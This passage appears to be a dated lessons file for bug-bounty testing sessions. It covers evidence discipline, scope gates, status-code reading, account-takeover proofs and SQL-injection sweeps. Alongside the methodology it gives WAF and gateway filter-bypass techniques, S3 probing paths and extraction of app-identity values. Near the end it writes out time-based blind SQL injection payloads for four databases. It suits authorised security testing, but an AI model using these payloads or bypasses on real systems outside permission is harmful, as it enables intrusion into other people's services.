triage desk that the tester did their homework.

### L-NOIDINBUNDLE - prove whether a client-supplied app id exists before blaming the missing package

Mobile security SDKs often key their registration to an **app identity** that
is derived from the installed package's signing certificate
(`android:apk-key-hash:` + base64 of the certificate digest). When a chain
dies at such a check, the instinctive conclusion is "we need the package".

Read the SDK's **initialisation bundle** in the client before accepting that.
If the client puts an explicit application id into the bundle, the id is in
the app's code and the chain is **not** blocked - it was never really blocked
and the next session wasted its time looking for a file that was already
needed. If the bundle carries only a licence and feature flags, then the id is
computed from the installed package and the conclusion is **definitive**, not
an assumption - and you can state that as a characterised boundary instead of
an open question.

Either way the test is cheap (read one method) and the answer changes what the
next session does.

### L-PKGID - a facet/app id computed from the signing certificate is a hard boundary

When a registration payload is rejected by a vendor relying party and the
payload carries an **app/facet id** computed from the installed package's
signing certificate, the chain is blocked on the package. This is worth
stating crisply in the report rather than leaving as "we could not complete
this step":

* say exactly which value is needed and how it is derived
  (`"android:apk-key-hash:" + base64(digest(signingCertificate))`);
* say where it lives (the package's signing block), and that it is not
  published on any in-scope host;
* and confirm by reading the client's SDK init that the app does **not** pass
  the id explicitly, so there is no shortcut.

That turns an unexplained failure into a **characterised boundary**: the
triager can see the chain was taken to its end and where it stops, and the
next session does not re-spend a day trying to derive a value that cannot be
derived.

Then keep the **proven** impact separate and score only that. A missing
authorization that hands out a principal-bound artefact is a real finding on
its own; a chain that would have become a takeover is not.

---

## General lessons (2026-11-06, late block - TTL bounds and client-side allowlists)

### L-TTLBOUND - "permanent" is an assertion; a TTL is a measurement

A one-shot server-side slot (a registration record, a claim, a nonce, an
invite) is often described in a report as making the denial **"permanent"**.
That word is a claim about a duration you did not measure, and it is the
easiest word in the whole report for a triager to disprove: they wait for the
slot to clear, it does not, or it does, and either way the report's credibility
goes with it.

Measure it instead, with a **lower bound**:

* re-issue the *exact* request that consumed the slot, against the *same*
  identity, at a later time;
* include a **fresh** identity as a control, created in the same run - without
  it you cannot tell "the slot is still consumed" from "the service changed
  behaviour";
* report the **bound you observed** - "still consumed 48 hours later, no
  expiry observed" - and not the word "permanent".

This costs one request and it converts the weakest sentence in an impact
section into the strongest one, because a measured bound cannot be argued
with. If the slot *does* clear, that is equally good news to have found before
submission rather than after.

Apply the same discipline to every temporal word: "permanently", "forever",
"irreversibly", "cannot be recovered".

### L-ALLOWLIST - a client-side allowlist is not a server-side control

Mobile and web clients routinely carry an allowlist in a **feature flag** or a
bundled configuration - a list of customer ids allowed to use a manual,
high-value path ("rebinding", "override", "manual input", "emergency
access"). The client checks the list before it lets the user type an id in.

That check is **client-side**. It stops the app's own UI, and it stops
nothing else.

To prove the server does not enforce the list, use an identity that **cannot
be on it**: create the identity **during the probe run**. A list that was
fetched from a configuration service before the identity existed cannot
contain it. If the server issues a customer-bound artefact for that fresh
identity, the allowlist is client-side only, and the server-side fix cannot be
"the app already limits who may do this".

State the residual honestly: a configuration service *could* push a new id at
runtime, but that is a configuration question, not a server-side control, and
the server must resolve and authorize the subject itself.

---

## General lessons (2026-11-06, second block - production parity, gateway filters, cached verdicts)

### L-PRODPARITY - a staging proof is not a production proof; test both

A defect proven against a staging, UAT or sandbox deployment is a defect in
**that deployment**. The production deployment is a separate system with its
separate configuration, its separate gateway rules and its separate customer
base, and it may differ in **both** directions: production may have the same
defect, or it may have a compensating control that staging lacks.

Before submitting, ask the question explicitly: *has this been tested against
production?* If the production surface has never been exercised at all, that
is the highest-value thing left in the engagement, and it is usually one
script and a few minutes.

Two disciplines make it safe:

* **Do not carry an assumption across.** Re-run the *same* proof against
  production rather than reasoning that production must behave the same.
  Production may answer a different status code for the same request, and the
  difference is itself the finding.
* **Do not name a real customer.** To prove an authorization defect you need
  an identity that exists, and on production you cannot borrow one. Create
  your own through the public signup flow, and then **state plainly in the
  report** that the target was a reporter-created synthetic account, that no
  real customer id was guessed, sequentialised or enumerated, and that the
  mechanism is identical to the one proven elsewhere.

The same discipline applies to every other surface, not just auth: if a
`sweep` was run against one host, it has not been run against its sibling.

### L-GWAFILTER - a gateway rule is a rule on the literal request, not on the behaviour

When an edge device blocks a request with `403` / "Access Denied" and an
empty body, it has filtered **the request it saw**. It has not necessarily
stopped the behaviour. Two ways the behaviour usually survives:

* **A different spelling of the same instruction.** A rule that matches a
  header *value* does not match a value in a query parameter, a differently
  cased value, or a value the server accepts under another route.
* **A different route to the same branch.** If the server exposes the same
  operation as a *menu entry* as well as through a header, filtering the
  header filters only the header. Always look for the second, less obvious
  path: the menu, the choice index, the default branch, the REST alias, the
  WebSocket upgrade.

The test that settles it: **make the request that the filter allows, and
read what the server actually did.** If the response is the operation you
wanted, the rule was incomplete. If it is something else - a menu, an empty
result, a different branch - the rule covered the only route.

Then say plainly which of the two you found, and never present a `200` from
the filter as proof that the *blocked* behaviour is reachable.

### L-CACHEBUST - the same request-id on different requests means a cached response

If several different requests come back with the **same** correlation id,
they were not evaluated separately - a cached response object was served to
each of them. A cached verdict is the worst possible basis for a conclusion,
because it says nothing about the request you just sent.

Before concluding anything from a gateway or CDN response:

* add a per-request cache-buster (a harmless unique query parameter) to every
  request and compare;
* keep the request id of every response and check whether it varies;
* if it does not vary, the response you are reading is a **cache entry**, and
  the rule that produced it may have been produced by an earlier request -
  possibly your own.

This also explains the "the same request behaves differently each time"
symptom that gets misfiled as a rate limiter. It may be neither a rate
limiter nor a policy - it may be a cached error page served by URL.

### L-CASEVAR - a value the filter rejects but the server ignores is not a bypass

Case variants are the classic first move against a case-sensitive filter, and
the classic first mistake in reporting one.

If `X-Foo: value` is blocked but `x-foo: value` is not, that proves the
**filter** is case-sensitive. It does **not** prove the behaviour is
reachable: the server may match the value case-sensitively too, in which case
the variant selects nothing and the response is a different branch entirely
(a menu, an empty result, the default node).

Settle it by reading the response. A menu listing the available operations
means the server ignored your value. A challenge, a token, a record, or any
artefact that names the thing you targeted means the behaviour is reachable
and the filter was incomplete.

A filter that can be walked around is a finding worth reporting on its own -
but only after you have proved the *behaviour* survives, not just the
*string*.

---

## General lessons (2026-11-06, third block - live routes, protocol-native probing, stale corpora)

### L-LIVEROUTE - on an allow-list gateway, the status code is the map

When an API gateway fronting an app answers `404` for everything you throw
at it, the paths you get `404` on are the paths that do not exist. A path
that answers **anything else** - `401`, `403`, `405`, `400` - is a route the
gateway *knows about*, and it has just told you so.

That difference is worth a lot:

* `404` -> the route does not exist.
* `401` -> the route exists and wants credentials.
* `403` -> the route exists, the credentials satisfied one policy, and a
  **second** policy rejected the request. (This is the interesting one: it
  means you have found the credential and the thing that is stopping you is a
  second, separate rule - which is often the rule worth attacking.)
* `405` -> the route exists, the method is wrong.

So when a sweep returns a wall of `404`s with a single outlier, **read the
outlier**. It is the whole lead.

And once you know a route is a socket, a stream or a different protocol,
probe it *as that protocol*, not as a URL. A plain `GET` to a WebSocket
route answers `400` and tells you nothing; a real RFC 6455 handshake (with
`Upgrade`, `Connection`, `Sec-WebSocket-Key`, `Sec-WebSocket-Version`) is
what the route is actually for.

### L-SEMANTICSPROBE - probe a service with ITS semantics, not with generic web paths

A generic web path sweep (`/.git/HEAD`, `/.env`, `/actuator/env`,
`/swagger.json`) against an S3 bucket answers **identically** whether the
bucket is locked down or wide open, because S3 answers "not this object" for
everything. The sweep returns a wall of `AccessDenied` and the tester
concludes "closed" - having learned nothing.

Probe the service with **its own API**:

* S3 - `?list-type=2` (and the `?prefix=` / `?delimiter=` forms) for listing,
  and the sub-resources `?acl`, `?policy`, `?cors`, `?website`, `?versioning`,
  `?location`, `?uploads`, `?logging`, `?notification`, `?lifecycle`,
  `?tagging`, `?requestPayment`, `?object-lock`, `?encryption`,
  `?publicAccessBlock` - `?policy` alone discloses the bucket policy, which
  names other buckets and the account.
* Also ask for the **objects that matter**: `index.html`, `robots.txt`,
  `sitemap.xml`, `.env`, `package.json`, and above all **`*.js.map` source
  maps** - a published source map is the entire original source, with real
  variable names and internal paths.
* The same rule for every other protocol: speak its dialect, not yours.

### L-STALECORPUS - your downloaded corpus may be from a build that no longer exists

A bundle scan is only as good as the bundle it scanned. Before you trust
your own results, check the corpus against the live deployment:

* re-read the **build id / version / etag** the site serves now and compare
  it with the one your corpus was captured from (a Next.js `buildId`, a
  `webpack` hash in the runtime, an `X-Amz-Version-Id`, a `Last-Modified`);
* if they differ, **re-scan**. A scan of a stale corpus is not a negative
  result about the live site, it is a statement about a file that is no
  longer served.

The same applies to an APK, an IPA, a container image and a mobile bundle -
and it is the difference between "I looked" and "I looked at what is
actually running".

### L-STATICEXPORT - a static export has a fixed path set, so there is nothing to reflect

When a site is a static export, its dynamic-looking routes
(`/blog/[slug]`, `/faq/[slug]`) are **not** dynamic: the set of paths was
fixed at build time from real content, and anything else answers `404`.

That closes the whole family of slug-reflection questions at once - no
reflection, no open redirect through the slug, no DOM XSS - and it is worth
establishing explicitly, because "the slug is reflected" is a claim a
reviewer will test, and the honest test is four payload shapes per route
family against the live site.

---

## General lessons (2026-11-07, fourth block - observer integrity, tenant boundaries, unadjudicated mutations)

### L-OBSERVER - a control that errored has NOT been observed

The most dangerous artefact in a bug-bounty report is a **control that
failed to print**. A probe that ends with `decode failed`, `KeyError`,
`NoneType has no attribute` or a stack trace has **not** produced a
verdict - it has produced a *silent gap* in the middle of a narrative that
reads as if it did.

The trap is that everything else in the run is usually fine. The verdicts
sit on a different code path, so the log looks healthy, and the one line
that failed is exactly the line nobody re-reads.

**The rule:** grep your own logs for `failed`, `error`, `Traceback`,
`None`, `?` and `<<` before you write a single sentence of conclusion. If a
control line is an error, **the control did not run** - go back and run it
again with the observer fixed, and let the evidence file show the value.

**And say so in the report.** A one-line honesty note - *"the probe's own
decoder raised here; the verdicts are on a different path and are
unaffected; the control was re-run separately and its log is attached"* -
costs nothing and protects every other claim in the document from being
discounted. A triager who finds an unexplained `decode failed` in an
evidence file and no note about it will reasonably assume the whole run is
sloppy.

A useful corollary: **an assertion that never fires is not a pass.** Write
the probe so that the success path *prints the value* and the failure path
*prints a different, unmistakable marker*. If both print nothing, you have
no result.

### L-TENANTBOUNDARY - a third-party broker's verdict is per-tenant, not per-vendor

When a backend hands work to a third-party broker - an identity provider,
an attesting relying party, a payment or risk vendor - that broker usually
serves **many tenants** from one deployment, and **each tenant has its own
policy**. A rejection you observed on tenant A says nothing about tenant B.

So a proof built on the broker's behaviour does not transfer across
environments when the broker's tenant changes. Check, before assuming a
staging proof covers production:

* the broker's host **and path prefix** - a `/dev/` prefix against a
  `/prod/` prefix is a different tenant;
* whether the request carries a tenant, realm, issuer or policy id that
  differs between the two;
* whether the app-identity or credential policy is per-tenant configuration
  (very often it is).

When it differs, **re-run the whole escalation on the other tenant**. Do not
carry the verdict across. Re-running is cheap; a wrong carry-over is a
report that says "verified in production" and is not.

### L-NOVAR - a mutation you cannot type-validate cannot be adjudicated for authorization

A GraphQL endpoint that answers every unauthorized mutation with a
**generic** error has told you about the *body*, not about the *credential*.
The request was rejected at validation, so the authorization decision was
never reached - the mutation is **unadjudicated**, not safe.

Split the mutation set by whether a **type-valid request can be built for
it at all**:

* a mutation whose arguments are **all optional or absent** can be sent
  with `{}` and no variables; that request is type-valid, so the server
  *must* reach an authorization decision. **Replay exactly those** - they
  are the entire adjudicable subset, and they are usually a small,
  hand-checkable handful.
* a mutation with a **required argument** cannot be asked the question
  without inventing a value, and the invented value is what creates or
  mutates state. **Leave those alone** and record them as *not adjudicated*.

Never let "the generic error came back for the other 147" be reported as
"the other 147 are protected". Say: *147 were not adjudicated, for a stated
reason*. That is a defensible sentence; the other one is not.

The same shape applies to any API with a typed body: if you cannot produce
a well-formed request, you cannot test the authorization on it.

### L-REFRESH - the wordlist is stale before the target is

An asset inventory built from a wordlist is only as current as the
wordlist. Before you treat "I probed every host" as coverage, **re-run the
enumeration** and diff it against what you have already tested.

On a mature programme the refresh is where new surface actually appears:
hosts that were never alive before, deployments that were stood up since
your last pass, and — commonly — a **new gateway product** fronting an
existing backend, which you would otherwise never think to probe because
you have never seen it before.

Two things make the refresh worth the time:

* keep the **never-probed** set as a first-class list and sweep it
  deliberately - "resolved but never probed" is the single most useful
  column in an inventory;
* a newly-discovered host is often the **shape** of a whole family (a
  `twilio.`, a `partner-onboarding.`, a `static-…`), so when one new name
  is live, look for its siblings.

### L-STATUSORIGIN - an edge status code is a routing answer, not an auth verdict

Intermediaries answer before the origin does, and their status codes are
about **routing and shape**, not about the credential:

* `404` - no route / no object.
* `401` - route exists, credential wanted.
* `403` - route exists, one policy passed and a **second** rejected.
* `405` - route exists, method wrong.
* `400` **with a body** - route exists and is complaining about the
  request; a `400` with an empty body on a host where everything else is
  `404` is a route that wants a different shape, not a dead route.
* `409` - the route exists and the resource is not in a servable state.
* `421 Misdirected Request` - the request was routed to a server that will
  not serve that host: a **Host-header or distribution split**, and a
  clean proof that the two deployments are separate distributions rather
  than one vhost.
* `200` **with an empty token** - the route exists and issued nothing;
  it is not a successful authentication.
* a **TCP connection that opens and then never completes the TLS
  handshake** - a **network filter**, not a request-level rule. There is no
  request to shape, so "bypassing the WAF" is the wrong frame entirely.

Read the body, not the code, before you decide what a status means. And
when a control distinguishes *filter* from *branch* - a value the filter
rejects but the server ignores, landing on a default chooser - **read the
returned menu**. A menu is not the branch.

---

## General lessons (2026-11-07, fifth block - app identity, pre-existing accounts, per-journey policies, auth levels)

### L-APPIDENTITY - an identity derived from a publicly distributable artefact is not a control

Mobile and desktop authenticators increasingly check that a request came from
*the app* rather than from a script. The check is usually an **app id** or
**facet id** derived from the application's own **signing certificate**
(e.g. a fixed prefix plus a hash of the DER certificate), sometimes with a
platform-specific prefix.

That value is **not a secret**. It is a pure function of an artefact the
attacker can simply download and install, and it identifies *which app*
produced a request - it cannot authenticate *who* produced it. A relying
party that treats it as an authentication factor has a check that every
user of the app passes for free.

**Two consequences for the hunt.**

1. When a chain stops at an app-identity rejection, **the artefact is
   usually already in your workspace** - an APK, an IPA, an installer, a
   CI build, a container image. Read the client SDK's derivation code first
   to prove exactly what the value is, then extract it. Do not assume it is
   unobtainable because a previous session could not obtain it.
2. When the value *is* unobtainable, it is usually only a **product
   identifier**, and the report should say so rather than claiming the chain
   is blocked.

**And the same logic applies to any "only the vendor app can do this"
claim**: if the check's inputs are all shipped to every user, it is a
product identifier. Ask what an attacker can compute from the artefact they
already downloaded.

### L-PREEXISTING - prove the takeover against an account that already existed

The strongest objection to any account-takeover proof is *"you took over an
account you had just created yourself"*. It is strong enough to close the
report on its own.

**Split the run across two processes.** The first creates one test account
and exits, writing only the account's id to a file. The second - holding no
cookie, no session, no token and no credential, and **creating nothing** -
reads that id and performs the takeover. If the takeover completes in the
second process, the account pre-existed the attack, and the objection has no
ground.

It costs one extra script invocation and it converts an argument into a
measurement. It also gives you the natural place to record the **boundary**
(the second attempt against the same account), because the boundary is a
property of the account's state and the state is now known to have been
consumed by the attack.

### L-AAIDPOLICY - the accepted authenticator set is per journey, and it is in the challenge

Attestation-based flows usually publish, in the challenge itself, the set of
**authenticator ids** the server will accept - often inside a `policy`
structure with `accepted` / `disallowed` lists, and often **different for
every journey** in the same tree. A device-registration journey and a
passcode-registration journey under the same authentication contract can
accept entirely disjoint sets.

**Read the accepted set out of the challenge and use one of those values.**
Hardcoding the constant you met in the first journey is the single most
common reason a later journey "fails on the payload": the payload is fine
and the identifier in it belongs to a different journey.

When a journey refuses a payload, **diff its challenge against the one that
works**, key by key: the policy, the header extension list, the operation
code, the version. The difference names the work that is actually missing -
in one observed case, the failing journey carried a different set of
authenticator ids **and** twice as many header extensions, which is what
identified it as a different kind of registration rather than a malformed one.

### L-AUTHLEVEL - an auth-level refusal is not an authorization verdict

When an API gateway sits in front of the origin, it enforces an
**authentication level** policy before the origin sees the request. A session
that authenticated successfully but at too low a level is refused with an
authorisation-shaped error (`INVALID_AUTH_TOKEN`, `insufficient_scope`,
`step-up required`, and so on), frequently with a `source` naming the
gateway.

**That refusal is a statement about the level, not about the object.** It
fires before any customer check, so it is **not** evidence that a
cross-tenant read failed - and equally, it is **not** evidence that the
object is protected. Two consequences:

* When testing an id-taking operation with a low-privilege session, a
  level refusal tells you nothing about authorization. You must raise the
  session's level first, or the operation is **unadjudicated**.
* When reporting a takeover, **measure and state what the stolen session
  does not reach.** "Profile data yes, financial operations no - the
  gateway refused on auth level before any customer check" is a sentence
  that makes the rest of the report trustworthy. A report that claims full
  account control without measuring the refusal is the one that gets
  closed.

### L-BOUNDARYMEASURE - measure what the credential does NOT reach

When you demonstrate access, the boundaries are part of the finding, not a
disclaimer bolted on afterwards. Measure them, in the same run:

* **which operations answer and which refuse** (and *why* they refuse);
* **what state the attack consumed** - re-run the victim's own identical
  request and show it is now refused;
* **whether the attack reaches an already-established account** or only
  fresh ones;
* **whether a neighbouring route works around the boundary** - and if it
  does not, say that too, with the measurement.

A negative measurement is worth as much as a positive one, and it is what
stops a reviewer from thinking you did not look. Two of the strongest
results in one session were negative: a second attempt against the same
account was refused (so the attack is bounded), and a neighbouring
migration route issued a token bound to the *caller* rather than to the
named principal (so that route is the same defect, not a second one).

### L-FALSEPREMISE - the blocker in your report can be a false premise

A report that says *"the chain stops because value X cannot be obtained"*
records a **statement about one session**, not a law. The next session may
find X sitting in a directory, in a build artefact, in a container layer, in
a package cache, or in a file the reporter downloaded weeks ago.

Before you write that sentence:

* search the workspace for the artefact the value is derived from - by name,
  by extension, by package id, by version string;
* check whether the *value* appears in any prior log, note or transcript;
* and if the value really is unobtainable, say **what it is** and **why it
  cannot authenticate anyone**, because "we could not compute it" is a
  statement about your tooling, not about the target.

When a report has shipped a claim like this and the premise turns out to be
wrong, **correct it in every artefact that carries it** - the report, the
findings register, the notes, the checklist - and mark the superseded
statement in place, with the revision that replaced it. Editing the report
silently leaves the next session reading a stale claim and re-deriving the
wrong conclusion.

---

## General lessons (2026-11-08, seventh block - generated numbers, provenance of rewritten values, document layout)

### L-GENERATEDNUM - a tool that rewrites numbers must know which numbers are its own

Numbers that appear in more than one artefact (a member count, a citation
count, an archive size, a line count, a token total) go stale the moment any
of those artefacts is edited. The reflex is to make them **generated**: a
script reads the built artefact and rewrites every occurrence in every
document.

**Do not implement that with a generic pattern.** The obvious version -
"replace every `NNN members` and every `X.XX MB`" - is wrong, because your
corpus contains **numbers of its own**: a directory that was 5.61 MB, a
decompile pruned of 30.35 MB, a backup zip of 2.78 MB, a sentence recording
that a build once grew to 933 members. A generic pattern cannot tell a
*generated* number from a *historical fact* that happens to have the same
shape, so it rewrites both. In one engagement this silently corrupted the
historical record of five documents, and the corruption was invisible: the
numbers still looked plausible.

The rules that make generated numbers safe:

* **Anchor the rewrite on the values you last wrote**, kept in a small state
  file. The script can then only ever undo or redo **its own** writes. A
  number it has never written is a number it must not touch.
* **Anchor numeric matches on a digit boundary.** `3.07 MB` must not be found
  inside `13.07 MB`.
* **Escape every pattern before it reaches the regex engine.** `**452**
  members` is literal text; unescaped, `**` is a repeat operator and the
  pattern either fails to compile or means something else entirely.
* **Format the replacement, and check what you actually wrote.** An
  unformatted template string (a percent-s placeholder) written into a
  document is a bug that looks like content. Read the file back after the
  write.
* **Assert that the historical facts survive.** Keep a list of the corpus's
  historical values and **fail the run** if a rewrite would remove one. A
  guard that is never exercised is not a guard - write a test that runs the
  *old* generic behaviour and asserts it *does* break a sentinel, then runs
  the anchored behaviour and asserts it does not.

**When a generated rewrite has already gone wrong, recover from the artefact
you built before the damage.** If the archive, the report or the log was
produced before the tool misfired, it still holds the correct text - take the
damaged documents back out of it **verbatim** rather than reconstructing them
by hand, and keep the damaged copies as a backup. A hand-reconstructed
historical number is a guess wearing the costume of a fact.

**The general lesson is not about regexes: a generated number needs a recorded
provenance.** The same discipline that proves every customer id in your
evidence is yours applies to every number a tool writes into your documents.
If a reader cannot tell which numbers you generated and which you observed,
the generated ones are not evidence of anything.

### L-PACKAGELAYOUT - put every document in one place, and keep the working set out of it

When a programme receives an archive plus a set of documents, the documents
must be findable. Scatter them across the project root and the reviewer
finds three of five. Consolidate every document - the reports, the cover
sheet, the register, the checklist, the scope note, the generated index -
into **one folder**, and say in the cover sheet exactly where each one lives.

Three things follow from the move, and all three are worth doing on purpose:

* **Paths are what every check is built on.** Update the scripts that
  construct paths, and sweep every absolute path in every document and
  assert each one exists. A checker that resolves paths it no longer
  verifies is worse than no checker.
* **A move finds real defects in your own tooling.** A consistency checker
  that identified reports by a *heuristic* ("does it contain the word
  Summary?") started failing the moment a non-report moved into the same
  folder. Replace heuristics with **explicit lists**, and narrow checks
  deliberately - and say in the notes what you narrowed, so a reviewer can
  confirm the check did not get weaker.
* **Keep the archive itself out of the documents folder**, at the top of the
  project, so the one file to hand over cannot be mistaken for part of the
  working set.

---

## General lessons (2026-11-08, eighth block - the render, and the whole-line anchor)

### L-RENDER - a broken table does not fail a structural scan, it fails to BE a table

Every check you write about a document reads the **source**: the claim is
present, the cited path exists, the row has the right words, the number is the
number your script wrote. All of those can be true of a document that renders
as a wall of pipes.

**A markdown table is not a table because it contains pipes.** It is a table
because it has a header row, a separator row, and contiguous data rows under
them. Break any one of those and the renderer ends the table there and prints
everything after it as literal text. The words are still in the file. The
reviewer reads a paragraph of `| 42 | the thing | that happened |`.

Three defect classes, all silent in the source:

* **A blank line inside the table.** It ends the table. A blank line *between*
  two tables is correct and must survive - the difference is that the row below
  a blank line starts its own header, or does not.
* **A row with the wrong number of cells.** The renderer drops the extra ones.
  A row with too few loses its tail silently.
* **A row split across two physical lines.** The tail stops being cells and is
  printed as a stray paragraph.

So the rule is: **render what the reader gets, not just what the source
contains.** A scan of the source proves the text is present. It proves nothing
about whether the text is a table. Those are different questions and only one
of them is what a triager experiences. Six defects of this class survived four
independent audits of a delivered report set - every audit was green, and the
register a reviewer opens first was rendering as prose.

**The mechanical gate.** Parse the document with a real markdown renderer and
assert:

1. no block of rows renders as a paragraph (a headerless row block);
2. every row's cell count equals its header's (escape-aware: `\|` is not a
   separator, and an unescaped `|` inside a code span in a cell is itself a
   defect);
3. no non-row line sits between two rows (a split row).

Then **self-test the gate**: one instance of each defect class, plus clean
documents that must produce nothing. A gate that cannot fail is worse than no
gate, because it manufactures confidence.

### L-ANCHOR - a generator that edits a document must anchor on whole lines

The bug class that produces broken tables in the first place is the **prefix
anchor**:

```python
t.replace(anchor, anchor + block, 1)      # anchor is a PREFIX of a longer line
```

The insert lands in the **middle** of that line, and the tail of the line is
orphaned onto its own physical line. For a table row the tail stops being
cells. The text is still in the file, so every "the document contains the
claim" check keeps passing and the damage ships.

Three rules, and they are cheap:

* **Anchor on a complete, unique line.** A helper that *refuses* an anchor
  which is only a prefix of a longer line turns a careful habit into a
  guarantee.
* **A prefix may LOCATE a line; the insert happens at the line boundary.**
  Sometimes the only stable handle on a line is a prefix, because the line's
  own text is regenerated on every run. That is fine - locate by prefix, then
  insert at the boundary.
* **Never append table rows without a header.** Rows with no header above
  them render as literal text, and no source-level check notices.

And a rule about the generator itself: **make it one-shot.** A script that
appends rows will, if it is ever run twice, append them twice - and the second
copy is a perfectly well-formed table, so no scanner will complain. Put a
guard at the top that refuses to re-run, and keep the guard honest: the
duplicate is invisible to everything except the row-number audit.

Both lessons have the same shape: **the thing you are checking is not the
thing that is delivered.** The source is not the render. The generator's
intent is not the generator's output. Check the delivered artefact, and make
the check mechanical.


---

## Lessons appended 2026-11-29 — an estate-wide SQLi screen, closed with proof

**The full worked lessons live in `hunt-sqli/SKILL.md` and `triage-validation/SKILL.md`.  The six
that change how this skill's own steps are executed:**

1. **THE ECHO'S ENCODING LIST IS NEVER FINISHED -- USE THE FORM-INDEPENDENT TEST.**  The two
   payloads of a boolean pair differ in **exactly one character**, so **a response that differs
   only in that character is an echo**, whatever encoding carries it.  **Do not extend the
   encoding list; the list is never finished.**  (A list-based normaliser produced 122 false
   survivors whose diff region was literally `1` against `2`.)
2. **THE CONTROL AGAINST ITSELF IS THE LAST DISCRIMINATOR.**  **Request the control twice.**  If
   the two control responses differ in the same region as the candidate, that region is the
   host's own noise -- a correlation UUID, a random hex token, a status digit, a CSRF token --
   and the candidate is dead.
3. **A PROBE THAT RETURNS STATUS 0 FOR EVERY REQUEST MAKES EVERY CANDIDATE READ AS "IDENTICAL",
   AND THE SWEEP PRINTS A BEAUTIFUL ZERO THAT IS COMPLETELY VOID.**  **THE CONTROL: ONE REQUEST
   TO A HOST YOU KNOW ANSWERS, AND THE STATUS MUST NOT BE 0.**
4. **A WAF SIGNATURE SEARCHED IN A TOO-SMALL WINDOW FINDS NOTHING.**  A block page can be 30 KB
   with its title at byte 2 000.  **Search the whole body, know that `418` is a WAF status, and
   read the `Server` header** -- some WAFs name themselves only there.
5. **A BYPASS THAT HAPPENS ONCE IS NOT A BYPASS.**  **Re-request the obfuscated form.**  One host
   answered `200` for it once and the block page on every repeat.
6. **THREE DISCOVERY SOURCES, THREE DISAGREEING SETS -- AND THE CERTIFICATE-SAN VECTOR IS THE ONE
   THAT FINDS SIBLINGS NOBODY NAMED.**  It is also the one most often left unused (in one estate
   it had covered **23 hosts out of 6 826**).  **Run it over every live host.**  And **test the
   wildcard zones with a random label before spending any request on a target.**

**AND THE PATH-MOUNTED RULE, WHICH THE SQLi STEP DEPENDS ON:** **A HOST THAT ANSWERS `404` AT
THE ROOT MAY STILL SERVE A REAL API UNDER A PREFIX** -- one host served a complete
git-hosting REST API at `/api/v4/...` while its root `404`ed, and another served an OIDC
discovery document at `/.well-known/openid-configuration` with a `404` root.  **PROBE THE
PREFIXES AND JUDGE THE DOCUMENT, NOT THE STATUS.**


---

## Lessons appended 2026-11-29 (fifth block) — the closure was on guessed parameter names, and the "new hosts" were names

**THE SEVEN POINTERS THIS HUNT LEARNED, EACH ONE OF WHICH CHANGED A NUMBER:**

1. **A CLASS CLOSED ON GUESSED PARAMETER NAMES IS NOT CLOSED.**  The estate sweep used eight names
   (`id`, `q`, `search`, `filter`, `sort`, `name`, `user`, `order`).  **WordPress's `s` and
   `rest_route`, ServiceNow's `sysparm_query`, and GitLab's `order_by` were not among them.**
   **Mine the application's own vocabulary from its bundles and send THOSE** -- 586 names across
   50 hosts here, ranked: `Q`, `dir`, `email`, `id`, `ids`, `name`, `offset`, `project`, `q`,
   `query`, `state`, `status`, `type`, `username`, `value`, `directoryId`, `dataType`, `blockid`,
   `cacheID`, `client_id`, and on ServiceNow `sysparm_query`, `sysparm_name`, `sysparm_sys_id`,
   `sysparm_ref_list_query`.  **A product's own parameter names come from its own specification,
   not from a guess.**
2. **A PRODUCT-SPECIFIC PARAMETER IS A DIFFERENT CODE PATH.**  `?rest_route=/wp/v2/posts&search=<P>`
   and `?s=<P>` do not reach the same query builder.  **Send both.**
3. **THE MINED LIST IS DOMINATED BY MINIFIED IDENTIFIERS.**  `n`, `e`, `o`, `i`, `c[1]`, `n[a]` --
   a one-letter name is not a parameter.  **But the filter must be applied AFTER the priority
   list, or it silently drops the name that was the finding.**
4. **A CERTIFICATE SAN IS A NAME, NOT A HOST.**  **47 SAN names -> 9 resolve, 38 NXDOMAIN** --
   the names of decommissioned services still carried on a shared certificate.  **Resolve every
   SAN name before calling it a host, and keep both counts.**
5. **THE CORPUS FILE IS NOT THE SCOPE.**  It held 27 819 names of which 6 826 are in scope.
   **Every harness re-applies the scope gate itself, at load time, before the first request.**
6. **WRITE THE HARNESS'S SHA-256 INTO ITS OWN OUTPUT.**  A WAF check was added mid-session while
   four parallel workers were already running against the older file; their first pass produced
   240 DIFFERENTIAL rows that were ALL false positives (the old `--waf` path had no WAF check, so
   the block page's per-request alarm id read as a differential).  **One worker caught it, re-proved
   all 240 by hand, re-ran, and recorded the hash.  Two runs of "the same" harness are two runs of
   two different harnesses.**
7. **A ROOT-LEVEL SWEEP TESTS A PAGE THAT DOES NOT EXIST.**  The prefix probe found 7 411
   endpoints over the 294 application-bearing new hosts; **522 answer `200` and 133 answer `401` --
   655 answering endpoints over 65 hosts, every one of them invisible to a sweep at the root.**
   **Judge the DOCUMENT, not the status.**

**AND THE MEASURED RESULT OF ALL SEVEN:  the estate's eight parameters (109 216 requests) -> 0
differentials; the 313 mined parameters (1 130 requests) -> 0; the seven product-specific
parameters on every WordPress host -> 0; the 655 path-mounted endpoints x 17 parameters -> 0;
512 requests sent THROUGH the WAF on the sixteen hosts the WAF had blinded -> 0.**

---

## Lessons appended 2026-11-29 (sixth block) — the FOURTH CHANNEL: THE TIMING ONE, WHICH NO SWEEP SENDS

**THE SQLi CLASS HAS FOUR CHANNELS.  A SWEEP THAT EXERCISES THREE HAS NOT CLOSED IT.**

| # | the channel | what it shows |
|---|---|---|
| 1 | **the DIFFERENTIAL** | the two halves of a boolean pair differ |
| 2 | **the ERROR SIGNATURE** | a DBMS error string in a body |
| 3 | **the WAF** | the payload was blocked before it reached anything |
| **4** | **THE TIMING** | **the response arrived 4 s late** |

**CHANNEL 4 PRODUCES NO DIFFERENTIAL AND NO ERROR -- IT PRODUCES A DELAY, AND ONLY A DELAY.**  **SO
A HOST WITH A BLIND TIME-BASED INJECTION READS AS `ECHO` IN EVERY DIFFERENTIAL SWEEP, AND `ECHO` IS
INDISTINGUISHABLE FROM A CLEAN HOST.**  **In this estate `SLEEP` / `pg_sleep` / `WAITFOR DELAY`
appeared in NO harness: not the estate sweep (109 216 requests), not the per-host harness, not the
path-aware sweep, not the precision sweep.**

**THE FIX COSTS FOUR EXTRA REQUESTS PER (HOST, PARAMETER):**  `1' AND SLEEP(4)-- -` (MySQL),
`1'; SELECT pg_sleep(4)-- -` (PostgreSQL), `1'; WAITFOR DELAY '0:0:4'-- -` (MSSQL),
`1' AND DBMS_PIPE.RECEIVE_MESSAGE('a',4)-- -` (Oracle).

**THE VERDICT IS A DIFFERENTIAL IN TIME, AND BOTH HALVES MUST HOLD:**
